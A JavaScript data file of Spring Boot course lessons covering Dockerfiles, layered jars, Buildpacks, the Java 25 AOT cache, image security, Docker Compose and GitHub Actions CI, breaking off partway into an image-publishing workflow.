(function () {
  const { J, h, h3, p, ul, ol, code, note, tip, warn, table } = window.B;

  window.LESSONS_EN = window.LESSONS_EN || {};
  Object.assign(window.LESSONS_EN, {

    /* ───────────────────────── LESSON 64 ───────────────────────── */
    64: {
      time: '140 min', level: 'Advanced',
      goals: [
        'Understand what a container image is and why Spring Boot uses layered jars to keep images small and builds fast',
        'Write a proper multi-stage Dockerfile for Spring Boot 4 / Java 25 (split layers, run as non-root)',
        'Use Cloud Native Buildpacks (spring-boot:build-image) when you do not want to write a Dockerfile',
        'Reduce startup time with the Java 25 AOT cache',
        'Apply image security practices: no secrets in layers, immutable tags, vulnerability scanning, SBOM',
      ],
      blocks: [
        h('1. Container images: the concepts you need'),
        ul([
          'An <strong>image</strong> is a read-only package made of a minimal file system + your application + launch configuration; a <strong>container</strong> is a running process started from that image, isolated from the rest of the machine.',
          'An image consists of several stacked <strong>layers</strong>; Docker caches each layer. If a layer does not change, it does <em>not need to be rebuilt</em> and <em>does not need to be downloaded again</em>.',
          'A <strong>registry</strong> (Docker Hub, GitHub Container Registry, ECR, GAR…) stores and distributes images; an image has a <em>name + tag</em> and a <em>digest</em> (a hash of its content, immutable).',
          'The same image runs identically on your machine, the CI machine and production: differing configuration is supplied <em>from outside</em> through environment variables (lesson 32).',
        ]),
        code(J`
Dockerfile ──docker build──► IMAGE (layers, with tag/digest) ──docker push──► REGISTRY ──pull──► host machine ──► CONTAINER
`, { lang: 'text' }),
        warn('A Spring Boot <code>fat jar</code> (a single jar containing every library) put into an image with <code>COPY app.jar</code> produces <strong>one huge layer</strong>: changing a single line of code means rebuilding and pushing all 80 MB of libraries again. Layered jars solve exactly this problem.'),

        h('2. Layered jar'),
        p('Boot packages the jar into <strong>layers ordered by how often they change</strong> (the <code>layers.idx</code> file inside the jar). That order is also the order in which they should go into the image (least-changing at the bottom):'),
        table(['Layer', 'Contains', 'Change frequency'], [
          ['<code>dependencies</code>', 'Released libraries (not SNAPSHOT)', 'Rarely (on version upgrades)'],
          ['<code>spring-boot-loader</code>', 'Spring Boot loader classes', 'Rarely'],
          ['<code>snapshot-dependencies</code>', 'SNAPSHOT-version libraries', 'Occasionally'],
          ['<code>application</code>', '<strong>Your</strong> classes and resources', '<strong>Every commit</strong>'],
        ]),
        p('The <code>tools</code> jarmode extracts the layers into directories:'),
        code(J`
java -Djarmode=tools -jar my-app.jar help               # commands: extract, list-layers, sbom, help
java -Djarmode=tools -jar my-app.jar list-layers        # list the layers
java -Djarmode=tools -jar my-app.jar extract --layers --destination extracted
`, { lang: 'bash' }),

        h('3. Multi-stage Dockerfile'),
        p('This is the Dockerfile from the official Spring Boot 4.2 guide (updated to Java 25):'),
        code(J`
# --- Stage 1: extract the layers in a temporary container ---
FROM bellsoft/liberica-openjre-debian:25-cds AS builder
WORKDIR /builder
ARG JAR_FILE=target/*.jar
COPY §{JAR_FILE} application.jar
RUN java -Djarmode=tools -jar application.jar extract --layers --destination extracted

# --- Stage 2: the actual runtime image, only copying the layers ---
FROM bellsoft/liberica-openjre-debian:25-cds
WORKDIR /application
COPY --from=builder /builder/extracted/dependencies/ ./
COPY --from=builder /builder/extracted/spring-boot-loader/ ./
COPY --from=builder /builder/extracted/snapshot-dependencies/ ./
COPY --from=builder /builder/extracted/application/ ./
ENTRYPOINT ["java", "-jar", "application.jar"]
`, { lang: 'dockerfile', title: 'Dockerfile' }),
        code(J`
./mvnw -B package -DskipTests
docker build -t library-api:dev .
docker run --rm -p 8080:8080 -e SPRING_PROFILES_ACTIVE=dev library-api:dev
`, { lang: 'bash' }),
        ul([
          '<strong>The order of <code>COPY</code> matters:</strong> put rarely-changing layers first and <code>application</code> last. When only your code changes, Docker reuses the cache of the first three layers: building and pushing the image takes only a few seconds and a few MB.',
          '<strong>Only a JRE is needed</strong> (not a JDK) in the runtime image: it is smaller and has a smaller attack surface. The Boot docs use <code>bellsoft/liberica-openjre-debian:25-cds</code> (which already includes CDS data); you can use another vendor\'s JRE (for example Eclipse Temurin) if you prefer, but keep the <em>same JVM</em> in every stage when using the AOT cache (section 5).',
          '<strong>The launch command is <code>java -jar application.jar</code></strong> on the extracted directory (no nested jars): faster startup and friendly to the AOT cache/CDS.',
          '<strong>Add a <code>.dockerignore</code></strong> (<code>target/</code> except the jar you need, <code>.git</code>, <code>.idea</code>, <code>*.md</code>, <code>.env</code>) so the build context stays small and no secrets leak into the image.',
        ]),
        h3('Run as a non-root user'),
        p('The Boot Dockerfile docs do not add <code>USER</code>, but it is a basic security practice: if an attacker takes over the application, they should not be root inside the container.'),
        code(J`
FROM bellsoft/liberica-openjre-debian:25-cds
RUN groupadd --system app && useradd --system --gid app --no-create-home app     # create an unprivileged user
WORKDIR /application
COPY --from=builder --chown=app:app /builder/extracted/dependencies/ ./
COPY --from=builder --chown=app:app /builder/extracted/spring-boot-loader/ ./
COPY --from=builder --chown=app:app /builder/extracted/snapshot-dependencies/ ./
COPY --from=builder --chown=app:app /builder/extracted/application/ ./
USER app
EXPOSE 8080
ENTRYPOINT ["java", "-jar", "application.jar"]
`, { lang: 'dockerfile' }),
        h3('Build the jar inside Docker (no Java needed on the build machine)'),
        code(J`
# Stage 0: compile with a JDK; cache Maven libraries between builds
FROM eclipse-temurin:25-jdk AS build
WORKDIR /src
COPY .mvn/ .mvn/
COPY mvnw pom.xml ./
RUN --mount=type=cache,target=/root/.m2 ./mvnw -B dependency:go-offline
COPY src/ src/
RUN --mount=type=cache,target=/root/.m2 ./mvnw -B package -DskipTests

# then continue with the "builder" and "runtime" stages as above, using: COPY --from=build /src/target/*.jar application.jar
`, { lang: 'dockerfile', title: 'Compile stage (optional)' }),
        note('In a CI pipeline (lesson 66) you usually build the jar and run the tests with Maven <em>first</em>, then just <code>COPY</code> the jar into the image: tests run with Testcontainers directly on the runner, not inside <code>docker build</code>. Choose whichever fits your team\'s workflow.'),

        h('4. Cloud Native Buildpacks: no Dockerfile needed'),
        code(J`
./mvnw -B spring-boot:build-image
# → docker.io/library/library-api:0.0.1-SNAPSHOT  (default name: artifactId:version)

./mvnw -B spring-boot:build-image -Dspring-boot.build-image.imageName=ghcr.io/acme/library-api:1.0.0
`, { lang: 'bash' }),
        ul([
          '<strong>Buildpacks</strong> automatically detect the Java application, pick a suitable JRE, optimize layers and configure runtime memory. A running <strong>Docker daemon</strong> is required on the build machine.',
          'Defaults in Boot 4.2: builder <code>paketobuildpacks/ubuntu-resolute-builder:latest</code> and run image <code>paketobuildpacks/ubuntu-resolute-run-tiny:latest</code> (very small, <em>no shell</em>). Change them with <code>spring-boot.build-image.builder</code> / <code>.runImage</code>; <code>pullPolicy</code> defaults to <code>ALWAYS</code>.',
          '<strong>The image runs as a non-root user</strong> by design (per the CNB specification).',
          '<code>devtools</code> and <code>spring-boot-docker-compose</code> are <strong>excluded</strong> from the image by default (<code>excludeDevtools</code>, <code>excludeDockerCompose</code>).',
        ]),
        code(J`
<plugin>
  <groupId>org.springframework.boot</groupId>
  <artifactId>spring-boot-maven-plugin</artifactId>
  <configuration>
    <image>
      <name>ghcr.io/acme/library-api:§{project.version}</name>
      <env>
        <BP_JVM_VERSION>25</BP_JVM_VERSION>                   <!-- choose the JRE version installed in the image -->
      </env>
    </image>
  </configuration>
  <executions>
    <execution>
      <goals><goal>build-image-no-fork</goal></goals>         <!-- bind to the package phase (do not use the build-image goal) -->
      <phase>package</phase>
    </execution>
  </executions>
</plugin>
`, { lang: 'xml', title: 'Configuration in pom.xml' }),
        table(['', 'Hand-written Dockerfile', 'Buildpacks'], [
          ['Control', 'Full control over every line', 'Convention-based; customize via <code>BP_*</code> environment variables'],
          ['Effort', 'You write and maintain it', 'Almost none'],
          ['OS/JRE patch updates', 'Manual (change the base image, rebuild)', 'Rebuilding picks up the latest builder/run image'],
          ['Size & security', 'Up to you', 'Minimal run image, non-root by default, includes an SBOM'],
          ['Best for', 'Deep customization, Docker-savvy teams', 'Teams that want fast standardization with little maintenance'],
        ]),
        note('The full list of <code>BP_*</code>/<code>BPL_*</code> variables (including runtime memory configuration) is in the <em>Paketo Spring Boot buildpack</em> documentation, not in the Spring Boot docs. Also note: the <code>tiny</code> run image has no shell, so you cannot <code>docker exec -it … sh</code> into it (lesson 63 covers diagnostic containers).'),

        h('5. AOT cache: faster startup with Java 25'),
        p('The <strong>AOT cache</strong> (JEP 483) is a JVM feature that <em>reduces startup time and memory</em> by storing the results of class loading and linking from a training run. Spring Boot supports it for <strong>Java 25 and later</strong> and recommends it over the older CDS.'),
        code(J`
# Add to the Dockerfile, after the COPY commands and BEFORE ENTRYPOINT:
RUN java -XX:AOTCacheOutput=app.aot -Dspring.context.exit=onRefresh -jar application.jar    # training run, writes the cache
ENTRYPOINT ["java", "-XX:AOTCache=app.aot", "-jar", "application.jar"]                      # use the cache in the real run
`, { lang: 'dockerfile', title: 'AOT cache in the Dockerfile' }),
        ul([
          '<code>-Dspring.context.exit=onRefresh</code> starts the application until the Spring context is ready and then <strong>exits</strong>: a training run that serves no requests.',
          '<strong>The cache only works when</strong>: you use <em>exactly the same JVM</em> that created it (so both stages must use the same base image), the application has not changed, and the application is in <em>extracted form</em> (not a fat jar).',
          '<strong>Training-run pitfall:</strong> if your code connects to a DB or an external service <em>before</em> the Spring lifecycle starts, the training step at build time may fail; configure the application to disable those interactions during training.',
          'With Buildpacks (Java 25+): set the build variable <code>BP_JVM_AOTCACHE_ENABLED=true</code> in <code>&lt;image&gt;&lt;env&gt;</code>; the buildpack runs the training itself and stores the cache in the image (the <code>TRAINING_RUN_JAVA_TOOL_OPTIONS</code> variable adjusts JVM options for the training run only).',
          'The docs only say qualitatively "reduces startup time and memory" and give no numbers: <strong>measure it yourself</strong> on your own application (the end-of-phase project has a comparison table).',
        ]),
        note('For Java 24 and below, or when you need backward compatibility, there is the CDS alternative: train with <code>-XX:ArchiveClassesAtExit=application.jsa</code> and then run with <code>-XX:SharedArchiveFile=application.jsa</code>. With Java 25, however, the docs recommend the AOT cache.'),

        h('6. Image security and hygiene'),
        table(['Practice', 'Reason'], [
          ['<strong>Do not put secrets in the image</strong>: do not <code>COPY .env</code>, do not <code>ENV PASSWORD=…</code>, do not <code>ARG TOKEN</code> and then use it in <code>RUN</code>', 'Every layer can be read back (<code>docker history</code>, pull the image and open it); a secret is "frozen" in the image forever. Pass secrets at <em>run</em> time (lessons 32, 67); at build time use <code>RUN --mount=type=secret</code>'],
          ['<strong>Non-root</strong>, read-only file system where possible (<code>--read-only</code>, lesson 67)', 'Limits the damage if the application is compromised'],
          ['<strong>Immutable tags</strong> (<code>1.4.2</code>, <code>git-sha</code>); deploy by <strong>digest</strong> when you need certainty; never use <code>latest</code> in production', '<code>latest</code> points to different things over time: you do not know which version is running, and rollback is hard'],
          ['<strong>Pin the base image</strong> (specific version, ideally a digest) and update it deliberately (Dependabot, lesson 66)', 'Reproducible builds; you still receive security patches'],
          ['<strong>Scan the image</strong> for vulnerabilities (Trivy, Grype…) in CI', 'Catch CVEs in the OS and libraries before deployment (lesson 66)'],
          ['<strong>SBOM</strong>: <code>java -Djarmode=tools -jar app.jar sbom</code> or generated by the buildpack', 'Know exactly which components the image contains when a new CVE appears'],
          ['<strong>Small images</strong> (JRE instead of JDK, minimal run image)', 'Fewer packages = fewer vulnerabilities, faster pulls/pushes'],
          ['<strong>One process, logs to stdout, receives SIGTERM</strong> (array-form <code>ENTRYPOINT</code>, not wrapped in <code>sh -c</code>)', 'Graceful shutdown (lesson 67) needs the signal to reach the JVM; centralized logging (lessons 37, 62)'],
        ]),
        warn('<code>ENTRYPOINT java -jar app.jar</code> (shell form) or wrapping in <code>sh -c</code> makes <code>sh</code> PID 1 and it <strong>does not forward SIGTERM</strong> to Java: the container gets hard-killed after the timeout and graceful shutdown is lost. Use the array form <code>["java", "-jar", "…"]</code>. If you need shell variables, use <code>exec java …</code>.'),
        code(J`
docker history library-api:dev                    # see each layer and the command that created it (did any secret leak in?)
docker image ls library-api                       # image size
docker scout quickview library-api:dev            # (or: trivy image library-api:dev) vulnerability scan
`, { lang: 'bash' }),
      ],
      summary: [
        'Images are made of cached layers; a fat jar in one layer makes every commit cost the whole image: use a layered jar (<code>dependencies</code> → <code>spring-boot-loader</code> → <code>snapshot-dependencies</code> → <code>application</code>).',
        'Multi-stage Dockerfile: <code>java -Djarmode=tools -jar … extract --layers</code>, JRE only in the runtime image, array-form <code>ENTRYPOINT</code>, non-root, <code>.dockerignore</code>.',
        'Buildpacks (<code>spring-boot:build-image</code>): no Dockerfile, non-root by default, Boot 4.2 default builder/run image; <code>BP_JVM_VERSION</code>.',
        'AOT cache (Java 25): train with <code>-XX:AOTCacheOutput</code> + <code>-Dspring.context.exit=onRefresh</code>, run with <code>-XX:AOTCache</code>; same JVM, extracted form; measure it.',
        'Image security: no secrets in layers, immutable tags, vulnerability scanning, SBOM, small images, receive SIGTERM.',
      ],
      exercises: [
        { title: 'Dockerfile for Library API', desc: 'Write a multi-stage Dockerfile following the template, then build and run it. Change one line in a controller, rebuild, and observe which layers are reused from cache (<code>CACHED</code>) and which are rebuilt.', hint: 'Compare with <code>COPY</code>-ing the whole fat jar: build time and the amount pushed to the registry.' },
        { title: 'Non-root and .dockerignore', desc: 'Add an unprivileged user and a <code>.dockerignore</code>. Confirm with <code>docker run --rm library-api:dev id</code> (or by inspecting the process) that the application does not run as root.', hint: 'Watch out for write access to Tomcat\'s temp directory when the file system is read-only (lesson 67).' },
        { title: 'Buildpacks vs Dockerfile', desc: 'Also build with <code>spring-boot:build-image</code>. Make a comparison table: first/subsequent build time, image size, run user, whether there is a shell, launch command.', hint: '<code>docker image ls</code>, <code>docker inspect --format "{{.Config.User}}"</code>.' },
        { title: 'AOT cache', desc: 'Add an AOT cache training step to the Dockerfile. Measure startup time (the "Started … in … seconds" line) before and after, running 5 times per configuration and recording the average. Try changing the base image between the two stages to see the cache stop working.', hint: 'Run with the same CPU limit (<code>--cpus</code>) for a fair comparison.' },
        { title: 'Hunt for secrets in an image', desc: 'Deliberately add <code>ENV DB_PASSWORD=secret</code> and build; use <code>docker history --no-trunc</code> and <code>docker inspect</code> to see the password exposed. Fix it by passing it at run time and check again.', hint: 'This is the most serious mistake when pushing an image to a public registry.' },
      ],
      quiz: [
        { q: 'Why does a layered jar make building/pushing images faster?', options: ['Because it compresses better', 'Libraries (which rarely change) sit in their own cached layer; each commit only rebuilds the small <code>application</code> layer', 'Because it removes the JVM', 'Because Docker is not needed'], answer: 1, explain: 'Docker reuses unchanged layers, so most of the bytes do not need to be processed again.' },
        { q: 'The Java 25 AOT cache only works when?', options: ['Any JVM is used', 'The exact same JVM that generated it is used, the application is unchanged and in extracted form', 'The application is a fat jar', 'Graceful shutdown is disabled'], answer: 1, explain: 'The cache is tied to the JVM and the application content; with a fat jar it has no effect.' },
        { q: 'Why is <code>ENV PASSWORD=…</code> in a Dockerfile dangerous?', options: ['Slows the build', 'The value lives permanently in a layer; anyone who has the image can read it', 'Docker forbids it', 'Makes the image larger'], answer: 1, explain: 'Secrets must be passed at run time, not packaged into the image.' },
        { q: 'Why should you use the array form <code>ENTRYPOINT ["java", "-jar", "app.jar"]</code>?', options: ['Shorter syntax', 'The JVM receives SIGTERM directly so graceful shutdown works; the shell form makes <code>sh</code> PID 1 and blocks the signal', 'To run faster', 'Docker requires it'], answer: 1, explain: 'Without SIGTERM reaching the JVM, the container is hard-killed after the timeout.' },
      ],
    },

    /* ───────────────────────── LESSON 65 ───────────────────────── */
    65: {
      time: '110 min', level: 'Advanced',
      goals: [
        'Bring up the entire Library system (application + PostgreSQL + Redis + Kafka + Keycloak) with a single Compose file',
        'Use healthcheck, depends_on, networks, volumes, profiles and environment variables correctly',
        'Use Spring Boot\'s Docker Compose support during development (spring-boot-docker-compose)',
        'Distinguish Compose for dev, for tests (Testcontainers) and for production',
      ],
      blocks: [
        h('1. Compose: describe the whole system in one file'),
        p('Your application already needs PostgreSQL, Redis, Kafka, Keycloak, isbn-service… Running each with a long <code>docker run</code> command is something nobody can remember. <strong>Docker Compose</strong> describes everything in one <code>compose.yaml</code> file so the whole team can bring up the same environment with a single command.'),
        code(J`
services:
  postgres:
    image: postgres:17
    environment:
      POSTGRES_DB: library
      POSTGRES_USER: library
      POSTGRES_PASSWORD: §{POSTGRES_PASSWORD:-dev}           # taken from an environment variable / .env file; the default "dev" is only for learning
    ports:
      - "127.0.0.1:5432:5432"                                  # open ONLY to your machine, not to the network
    volumes:
      - pgdata:/var/lib/postgresql/data                        # data survives container removal
    healthcheck:
      test: ["CMD-SHELL", "pg_isready -U library -d library"]
      interval: 5s
      timeout: 3s
      retries: 10

  redis:
    image: redis:7-alpine
    ports: ["127.0.0.1:6379:6379"]
    healthcheck:
      test: ["CMD", "redis-cli", "ping"]
      interval: 5s
      retries: 10

  keycloak:
    image: quay.io/keycloak/keycloak:26.8.2
    command: start-dev --import-realm
    environment:
      KC_BOOTSTRAP_ADMIN_USERNAME: admin
      KC_BOOTSTRAP_ADMIN_PASSWORD: admin
    ports: ["127.0.0.1:8081:8080"]
    volumes:
      - ./keycloak/import:/opt/keycloak/data/import

  library-api:
    build: .                                                   # or image: ghcr.io/acme/library-api:1.0.0
    depends_on:
      postgres: { condition: service_healthy }                 # wait until the DB is READY, not just "started"
      redis:    { condition: service_healthy }
    environment:
      SPRING_PROFILES_ACTIVE: dev
      SPRING_DATASOURCE_URL: jdbc:postgresql://postgres:5432/library      # "postgres" is the service NAME
      SPRING_DATASOURCE_USERNAME: library
      SPRING_DATASOURCE_PASSWORD: §{POSTGRES_PASSWORD:-dev}
      SPRING_DATA_REDIS_HOST: redis
      SPRING_SECURITY_OAUTH2_RESOURCESERVER_JWT_ISSUER_URI: http://localhost:8081/realms/library
    ports: ["8080:8080"]

volumes:
  pgdata:
`, { lang: 'yaml', title: 'compose.yaml' }),
        code(J`
docker compose up -d                  # create and run in the background
docker compose ps                     # status (and health) of each service
docker compose logs -f library-api    # follow one service's logs
docker compose up -d --build library-api     # rebuild and restart ONLY the application
docker compose down                   # stop and remove containers (keep volumes)
docker compose down -v                # ... and remove volumes too (data is LOST)
`, { lang: 'bash' }),
        ul([
          '<strong>A service name is the host name inside the Compose network</strong>: the application calls <code>postgres:5432</code>, <code>redis</code>, not <code>localhost</code> (lesson 62). Conversely, from your own machine use <code>localhost</code> + the <em>published</em> port.',
          '<strong><code>depends_on</code> with <code>condition: service_healthy</code></strong> waits until the dependency is truly ready (thanks to <code>healthcheck</code>). A plain <code>depends_on</code> only waits for the container to <em>start</em>, so the application may still start before the DB accepts connections.',
          '<strong>Environment variables map to Spring properties</strong> (lesson 32): <code>SPRING_DATASOURCE_URL</code> ↔ <code>spring.datasource.url</code>. No need to edit configuration files inside the image.',
          '<strong>Named volumes</strong> (<code>pgdata</code>) keep database data across <code>down</code>/<code>up</code> cycles; <code>down -v</code> deletes them.',
          '<strong>Publish only the ports you need</strong> and bind infrastructure services to <code>127.0.0.1:</code>: exposing a DB/Redis/Kafka to the network is a classic security mistake.',
        ]),
        warn('Passwords such as <code>admin</code> and <code>dev</code> in the examples are <strong>only for learning on a personal machine</strong>. For shared environments, supply secrets via a <code>.env</code> file (add it to <code>.gitignore</code>, lesson 25), Docker secrets or a secret store; never commit them.'),

        h('3. Healthcheck, restart and resource limits'),
        code(J`
  library-api:
    …
    restart: unless-stopped                       # restart automatically on crash (does not apply if you docker stop it yourself)
    deploy:
      resources:
        limits: { cpus: "1.0", memory: 768M }     # resource limits (the JVM takes them into account: lesson 21, MaxRAMPercentage)
    healthcheck:
      test: ["CMD", "wget", "-qO-", "http://localhost:8080/actuator/health/readiness"]
      interval: 10s
      timeout: 3s
      retries: 6
      start_period: 40s                           # give the application time to start before failures are counted
`, { lang: 'yaml' }),
        note('A <code>wget</code>/<code>curl</code>-style healthcheck <strong>needs that tool inside the image</strong>. The minimal Buildpacks run image (<code>run-tiny</code>) has no shell or <code>wget</code>, so this approach does not work: in Compose use a runtime image that has the tool (or drop the application healthcheck and rely on logs), while in Kubernetes use an HTTP probe performed by the kubelet (lesson 67), so no tool is needed in the image.'),

        h('4. Spring Boot Docker Compose support (during development)'),
        p('Instead of running <code>docker compose up</code> yourself and then configuring URLs, you let Spring Boot handle it when you run the application from the IDE/Maven:'),
        code(J`
<dependency>
  <groupId>org.springframework.boot</groupId>
  <artifactId>spring-boot-docker-compose</artifactId>
  <optional>true</optional>
</dependency>
`, { lang: 'xml' }),
        ul([
          'When the application starts, Boot looks for <code>compose.yaml</code> in the working directory and runs <code>docker compose up</code>; it then <strong>automatically creates "service connections"</strong> from the containers (recognized by <em>image name</em>: <code>postgres</code>, <code>redis</code>, <code>mongo</code>, …) and configures <code>spring.datasource.*</code>, <code>spring.data.redis.*</code> with the exact mapped ports. You do not write URLs.',
          'When the application stops, Boot calls <code>docker compose stop</code>. If the services were <em>already running</em>, Boot only creates the connections and does not stop them.',
          'Customize with <code>spring.docker.compose.*</code>: <code>file</code> (Compose path), <code>lifecycle-management</code> (<code>none</code>, <code>start-only</code>, <code>start-and-stop</code>), <code>skip.in-tests</code> (skipped by default when running tests)… (check the Boot 4.2 docs for the full list).',
          '<code>docker</code> and <code>docker compose</code> must be in the PATH (Compose 2.2.0 or later).',
          '<strong>Development only:</strong> this dependency is excluded from the packaged jar by default (and from buildpacks images). Do not use it in production.',
        ]),
        table(['Purpose', 'Tool', 'Lifecycle'], [
          ['Everyday <strong>development</strong> in the IDE', '<code>spring-boot-docker-compose</code> (or manual <code>docker compose up -d</code>)', 'You control it; data is kept (volumes)'],
          ['<strong>Automated tests</strong> (CI, dev machine)', 'Testcontainers (lesson 46)', 'Per test run; clean data; containers disappear'],
          ['<strong>Trying the whole system</strong> (demo, e2e tests)', 'Full Compose including the application', 'Created with one command, destroyed with one command'],
          ['<strong>Production</strong>', 'Kubernetes / cloud platform (lessons 67, 69); Compose only for very small single-machine systems', 'Orchestrated by the platform'],
        ]),

        h('5. Organizing multiple environments and components'),
        code(J`
# Merge multiple files: base + overlay
docker compose -f compose.yaml -f compose.observability.yaml up -d       # lesson 62: adds Prometheus/Grafana/Loki

# Profiles: only enable some services when needed
services:
  kafka:
    image: apache/kafka:latest
    profiles: ["events"]                          # only runs with:  docker compose --profile events up -d
`, { lang: 'yaml' }),
        ul([
          '<strong><code>.env</code></strong>: Compose automatically loads a <code>.env</code> file in the same directory to substitute <code>${NAME}</code> variables in the file; put shared non-secret values here, and real secrets somewhere safe.',
          '<strong>Split by concern</strong>: <code>compose.yaml</code> (shared infrastructure), <code>compose.observability.yaml</code> (observability), <code>compose.override.yaml</code> (personal tweaks, merged automatically, add it to <code>.gitignore</code> if private).',
          '<strong>Secrets as files</strong>: mount them as files and read with <code>spring.config.import=optional:configtree:/run/secrets/</code> (lessons 32, 67): safer than environment variables because they are not exposed through <code>docker inspect</code>/the process list.',
          '<strong>Pin image versions</strong> (<code>postgres:17</code>, not <code>latest</code>) so everyone has the same environment; upgrading a version is a deliberate change (a PR).',
          '<strong>Sample data</strong> for dev: use a Flyway migration under the <code>dev</code> profile or a loader script; do not put real data in the repo.',
        ]),
        tip('Rule of thumb: <strong>Compose helps you reproduce an environment</strong>, it is not a "mini copy of production". Do not try to make Compose behave exactly the way production runs (autoscaling, rolling updates, network policies): that is the job of Kubernetes/the platform; use Compose for development, demos and testing the system.'),
      ],
      summary: [
        'Compose describes the whole system (application + infrastructure) in <code>compose.yaml</code>: create/destroy with one command.',
        'A service name is the host name on the network; <code>healthcheck</code> + <code>depends_on: service_healthy</code> for correct startup order; publish only the necessary ports, bound to <code>127.0.0.1</code>.',
        'Environment variables map to Spring properties; named volumes keep data; never commit secrets.',
        '<code>spring-boot-docker-compose</code> for development: automatic <code>up</code>, automatic service connections, automatic <code>stop</code>; not used in production.',
        'Dev: Compose; test: Testcontainers; production: Kubernetes/platform.',
      ],
      exercises: [
        { title: 'Bring up the whole system', desc: 'Write a <code>compose.yaml</code> with PostgreSQL, Redis, Keycloak and Library API (built from the lesson 64 Dockerfile). Use healthchecks and <code>depends_on: service_healthy</code>. Run <code>docker compose up -d</code> and call the API with a token obtained from Keycloak (lesson 49).', hint: 'Remember to set <code>issuer-uri</code> to match the address you use to request the token (lesson 49).' },
        { title: 'Startup order', desc: 'Remove <code>condition: service_healthy</code> (plain <code>depends_on</code> only), restart the whole system and observe the application reporting DB connection errors at first. Restore the condition and compare.', hint: 'You could add <code>spring.datasource.hikari.initialization-fail-timeout</code> or retries, but a healthcheck is the right solution for Compose.' },
        { title: 'Spring Boot Docker Compose', desc: 'Add <code>spring-boot-docker-compose</code>, remove the datasource configuration from <code>application.yml</code> for the dev profile and let Boot connect to the PostgreSQL in <code>compose.yaml</code> automatically. Run the application from the IDE, check that the containers are created automatically, then stop it and watch them get <code>stop</code>ped.', hint: 'Try <code>spring.docker.compose.lifecycle-management=start-only</code> to keep the containers running.' },
        { title: 'Compose security review', desc: 'List every published port and its bind address; every password in the file; every image that uses <code>latest</code>. Fix them (bind to 127.0.0.1, move passwords to an uncommitted <code>.env</code>, pin versions).', hint: '<code>docker compose config</code> prints the configuration after variable substitution: handy for checking.' },
      ],
      quiz: [
        { q: 'From the application container, which address is correct for connecting to PostgreSQL running in the same Compose project?', options: ['<code>localhost:5432</code>', '<code>postgres:5432</code> (the service name)', '<code>127.0.0.1:5432</code>', 'A public IP address'], answer: 1, explain: 'In the Compose network, the service name resolves to the container\'s address; <code>localhost</code> is the application container itself.' },
        { q: 'Why use <code>depends_on</code> with <code>condition: service_healthy</code>?', options: ['To run faster', 'To wait until the dependency is truly ready to accept connections, not just until the container has started', 'To disable the healthcheck', 'To open a port'], answer: 1, explain: 'A DB whose process has started is not necessarily accepting connections yet.' },
        { q: 'Which environment is <code>spring-boot-docker-compose</code> for?', options: ['Production', 'Development: automatically starts Compose and wires service connections; excluded from the jar/image by default', 'Tests only', 'All environments'], answer: 1, explain: 'Production is orchestrated by Kubernetes/the platform.' },
        { q: 'Why bind the database port as <code>127.0.0.1:5432:5432</code>?', options: ['To be faster', 'Only your own machine can reach it; the DB is not exposed to the whole network', 'Docker requires it', 'To use IPv6'], answer: 1, explain: 'A DB exposed to the network with a weak password is a very common security mistake.' },
      ],
    },

    /* ───────────────────────── LESSON 66 ───────────────────────── */
    66: {
      time: '150 min', level: 'Advanced',
      goals: [
        'Design a CI/CD pipeline for Spring Boot: build, test, package, security scan, push image, deploy',
        'Write a GitHub Actions workflow for Java 25 + Maven with caching and test reports',
        'Build and push an image to GitHub Container Registry; scan for vulnerabilities with Trivy',
        'Apply pipeline security: least privilege, pinned actions, secrets, OIDC, the pitfalls of pull_request_target',
        'Understand deployment strategy: environments, approvals, tagging/versioning, rollback, GitOps',
      ],
      blocks: [
        h('1. CI and CD'),
        table(['', 'CI (Continuous Integration)', 'CD (Continuous Delivery/Deployment)'], [
          ['Purpose', 'Every change is <strong>built and tested automatically</strong>, early and often', 'A change that passed testing is <strong>packaged and deployed automatically</strong>'],
          ['When', 'Every commit/PR', 'After merging into the main branch (or when a tag is created)'],
          ['Output', 'Pass/fail result, test reports', 'An image in the registry, a running build in staging/production'],
          ['Distinction', '—', '<strong>Delivery</strong>: ready to deploy, with a manual approval step. <strong>Deployment</strong>: automatically all the way to production'],
        ]),
        code(J`
 push/PR ─► build ─► unit+slice tests ─► integration tests (Testcontainers) ─► package ─► security scan
                                                                               │
 main branch: ──────────────────────────► build image ─► scan image ─► push to registry ─► deploy STAGING ─► smoke test ─► (approve) ─► PRODUCTION
`, { lang: 'text', title: 'A typical pipeline' }),
        ul([
          '<strong>Fast and trustworthy:</strong> feedback on a PR in under ~10 minutes. A slow or flaky pipeline makes people avoid or bypass it.',
          '<strong>Build once, deploy many times:</strong> build the image <em>once</em>, then that very image (same digest) goes through staging → production: do not rebuild for each environment.',
          '<strong>Branch protection:</strong> require checks to be green and a review before merging into <code>main</code> (lesson 25).',
        ]),

        h('2. A CI workflow with GitHub Actions'),
        code(J`
name: CI

on:
  push:
    branches: [main]
  pull_request:

permissions:
  contents: read                              # least privilege for GITHUB_TOKEN

concurrency:
  group: ci-§{{ github.workflow }}-§{{ github.ref }}
  cancel-in-progress: true                    # cancel the older run when a new commit arrives (do NOT apply to deploy jobs)

jobs:
  build:
    runs-on: ubuntu-latest                    # a Linux runner with Docker available: Testcontainers works
    timeout-minutes: 20
    steps:
      - uses: actions/checkout@v6
      - uses: actions/setup-java@v6
        with:
          distribution: temurin
          java-version: '25'
          cache: maven                        # cache ~/.m2, keyed on pom.xml and maven-wrapper.properties
      - run: ./mvnw -B verify                 # compile + test + integration tests (*IT) + package
      - uses: actions/upload-artifact@v4
        if: always()                          # upload reports even when tests fail
        with:
          name: test-reports
          path: |
            **/target/surefire-reports
            **/target/failsafe-reports
`, { lang: 'yaml', title: '.github/workflows/ci.yml' }),
        ul([
          'Action names and versions (<code>@v6</code>, <code>@v4</code>) are tags that <strong>may have changed</strong> by the time you read this: the GitHub docs and each action\'s README are often out of sync (you may see both <code>checkout@v6</code> and <code>@v7</code>). Check the latest version in each action\'s README, and use Dependabot to keep them updated (section 6).',
          '<strong><code>./mvnw</code> needs the execute permission</strong>: if CI reports "permission denied", run <code>git update-index --chmod=+x mvnw</code> and commit.',
          '<code>setup-java</code>\'s <code>cache: maven</code> stores Maven libraries between runs: it saves several minutes.',
          '<code>timeout-minutes</code> stops a hung job from eating your free minutes/your bill.',
          '<strong>Testcontainers tests</strong> (lessons 46, 55) work on <code>ubuntu-latest</code> because Docker is preinstalled; on macOS/Windows runners they usually do not.',
          '<strong>Native image tests</strong> (lesson 68) are slow: run them on a schedule (nightly) or on the main branch, not on every PR.',
        ]),

        h('3. Build, scan and push an image'),
        code(J`
name: Publish image

on:
  push:
    branches: [main]
    tags: ['v*']

jobs:
